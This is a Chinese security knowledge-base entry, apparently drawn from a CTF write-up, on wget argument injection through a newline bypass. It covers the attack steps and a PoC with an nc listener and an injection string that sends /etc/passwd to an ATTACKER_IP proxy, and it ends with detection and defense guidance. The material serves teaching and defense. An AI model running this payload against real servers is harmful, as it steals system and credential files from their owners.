---
id: web-generic-command-injection-wget-argument-injection-newline-body-file-exfil
title: wget 参数注入：换行绕过 URL 合法性校验，借 -e http_proxy 与 --body-file 把服务器本地文件 POST 到攻击者代理
type: scenario
domain: web
path: web/generic
technique: wget-argument-injection-newline-proxy-body-file-exfil
tags:
- web
- command-injection
- argument-injection
- wget
- newline-bypass
- file-exfiltration
- proxy
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V867
  verified_at: '2026-11-16T16:31:34+08:00'
  notes: 已对照 9981 FakeWget 段与截图核对：wget 页面回显、;|&反引号被替换空格、ls;\nwww.baidu.com 时 wget 把 ls 与 \nwww.baidu.com 当 URL、注入串 -e;http_proxy=...;--method=POST;--body-file=/etc/passwd 经 nc 收到 /etc/passwd、.bash_history 定位 flag 均与原文一致；已按截图（请求行 http://%5Cnwww.baidu.com/ 为字面 \n）修正换行 %0a 的表述与 PoC JSON。参数注入链成立，PoC 未本地执行
url: /docs/web/generic/web-generic-command-injection-wget-argument-injection-newline-body-file-exfil/
draft: false
kb_aliases:
- wget 参数注入
- --body-file 读文件外带
- -e http_proxy 注入
- 换行绕过 wget 校验
- FakeWget
---

## 一句话结论

当 Web 应用把用户输入直接拼进 `wget` 命令行、且只对输入做 URL 合法性与 shell 元字符过滤时，可用输入中的 `\n` 序列让 URL 合法性/grep 校验放行（原文 wget 请求行显示为 `http://%5Cnwww.baidu.com/`，即字面 `\n`），而实际交给 wget 的参数仍包含注入的选项；即使 `;`、`|`、`&`、反引号被过滤或替换成空格，仍可注入 `-e http_proxy=...`、`--method=POST`、`--body-file=/etc/passwd` 等 wget 选项，让 wget 读取服务器本地文件并作为请求体 POST 到攻击者代理，实现无 shell 的文件外带。

## 原理

- **参数注入而非命令注入**：目标不是执行任意命令，而是向已存在的 `wget` 进程注入额外选项。wget 支持 `-e command`（等价于在 wgetrc 中执行配置命令，可设置 `http_proxy`、`use_proxy` 等）、`--method=POST`、`--body-file=FILE`（旧版名 `--post-file`）——三者组合即“通过代理 POST 指定文件”。
- **过滤器把危险字符替换为空格反而帮助分参**：应用把 `;`、`|`、`&`、反引号等替换为空/空格后，注入串被空格切成独立 token，`-e` 正常吃到 `http_proxy=http://ip:port/`，`--method=POST`、`--body-file=/etc/passwd` 都被 wget 当作选项解析，最后的 `www.baidu.com` 当作 URL。
- **换行/`\n` 序列绕过合法性校验**：应用常用 `grep`/正则对输入做 URL 合法性检查。原文实测输入形如 `-e;http_proxy=...;--body-file=/etc/passwd;\nwww.baidu.com` 即可让校验放行；从 wget 回显看它把 `\nwww.baidu.com` 当作最终 URL（请求行 `http://%5Cnwww.baidu.com/`，即字面 `\n` 而非执行换行），校验具体实现原文未展开，但 `\n` 是绕过的关键分隔符。
- **为什么能外带**：目标服务器到攻击者代理的连接由 wget 自己发起，POST body 即 `--body-file` 指定的文件内容；攻击者只需在 `nc -lvp` 上收包，不依赖回显、不依赖命令执行权限。
- **前提**：输入进入 `wget` 的 argv（可能经 `sh -c` 拼接）；出网或代理可达；应用未改用参数数组 + `--` 分隔。

## 触发条件

- Web 应用存在“输入 URL 后由服务器下载”的功能，内部以 shell 字符串方式调用 `wget <用户输入>`。
- 应用过滤了空格/引号/`;|&` 等 shell 元字符（常见做法），但对 `\n`（换行/字面反斜杠-n）、`-` 开头的参数未做拦截。
- 目标可出网，或能访问攻击者指定的代理地址（HTTP 代理回连）。

## 利用步骤

1. 探测拼接与过滤：提交正常 URL（如 `www.baidu.com`）观察回显；再提交带空格、`;`、`|`、`&`、反引号的串，确认被过滤或被替换为空格。
2. 测试 `\n`：提交 `ls;\nwww.baidu.com`，wget 回显先把 `ls`、再把 `\nwww.baidu.com` 当作 URL（未执行命令），说明 `\n` 绕过了正则/`grep` 校验且 `;` 被替换为空格。
3. 构造参数注入串：`-e;http_proxy=http://<attacker>:<port>/;--method=POST;--body-file=/etc/passwd;\nwww.baidu.com`，分号会被替换为空格，形成 `-e http_proxy=... --method=POST --body-file=/etc/passwd www.baidu.com`。
4. 攻击者侧 `nc -lvp <port>` 监听，提交后收到 wget 以 POST 发来的 `/etc/passwd` 内容。
5. 读取更敏感文件（应用配置、SSH 私钥、flag、`.bash_history` 等）或据此定位应用根目录继续取文件。

## PoC

```bash
# 攻击者侧监听
nc -lvp 10007

# 注入串（表单/接口的 URL 输入框）
-e;http_proxy=http://ATTACKER_IP:10007/;--method=POST;--body-file=/etc/passwd;
www.baidu.com
```

提交后 wget 通过代理向攻击者发起 `POST http://%5Cnwww.baidu.com/`，请求体为 `/etc/passwd` 内容；监听端可直接收集文件。该方法在真实题目中成功外带 `/etc/passwd` 并进一步读取目标 flag 文件。

## 变体与关联

- **同族选项**：`--post-file`（旧名）、`-i file`（批量 URL 文件）、`--config=FILE`、`-O FILE`（写文件，可用于写 webshell 的前置）、`--load-cookies`、`--header`；配合 `-e robots=off` 等。
- **其它命令的参数注入**：curl（`--data @file`、`--proxy`、`-o`）、dig（`-f file`）、tar、git、ssh 的外部命令包装同样适用于“只校验 URL 不校验选项”的场景，见 [[ctf-web-dig-type-argument-injection-f-read-file]]。
- **WAF 绕过思路**：换行在多数按行匹配的校验中都能拆行；也可用 `\r`、制表符、编码后的空白测试。
- **边界**：目标为纯参数拼接且没有 `sh -c` 时同样成立；若应用使用 `subprocess` 数组且固定分隔或对每个参数做 URL 白名单，则失效。

## 检测与防御

- **代码层**：禁止把用户输入拼进 shell 命令；使用参数数组（如 `execve`）并对 URL 做协议/域名白名单校验，必要时以 `--` 结束选项解析。
- **权限与网络**：以低权限运行下载服务，限制出网与代理访问；禁止 wget 读取敏感文件（最小化可读范围）。
- **检测**：监控 `wget` 命令行中出现 `-e`、`--body-file`、`--post-file`、`--config`、`-i` 等非常规选项；告警请求参数含换行/`\n`（`%0a`/`%0d`/`%5C`）且同时出现 `http_proxy`/`--method`/`--body-file`；主机侧监控 wget 进程对外连接与异常 POST。
- **日志**：记录下载功能的完整请求参数与 wget 子进程 argv，便于溯源。
